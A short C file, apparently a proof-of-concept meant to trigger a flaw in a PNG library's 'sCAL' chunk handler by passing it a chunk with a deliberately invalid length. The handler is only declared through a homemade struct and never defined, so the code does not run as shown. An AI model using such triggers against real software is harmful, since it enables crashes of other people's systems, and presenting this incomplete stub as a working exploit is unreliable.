#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define PNG_SCAL_CHUNK 0x7363616C // 'sCAL'

typedef struct {
    unsigned int length;
    unsigned int type;
    unsigned char *data;
} png_chunk;

void png_handle_sCAL(png_chunk *chunk);

int main() {
    // Create a crafted PNG chunk with invalid length
    png_chunk chunk;
    chunk.length = 5; // Invalid length
    chunk.type = PNG_SCAL_CHUNK;
    chunk.data = malloc(chunk.length);
    memset(chunk.data, 0, chunk.length); // Initialize memory

    // This should trigger the vulnerability
    png_handle_sCAL(&chunk);
    free(chunk.data);
    return 0;
}
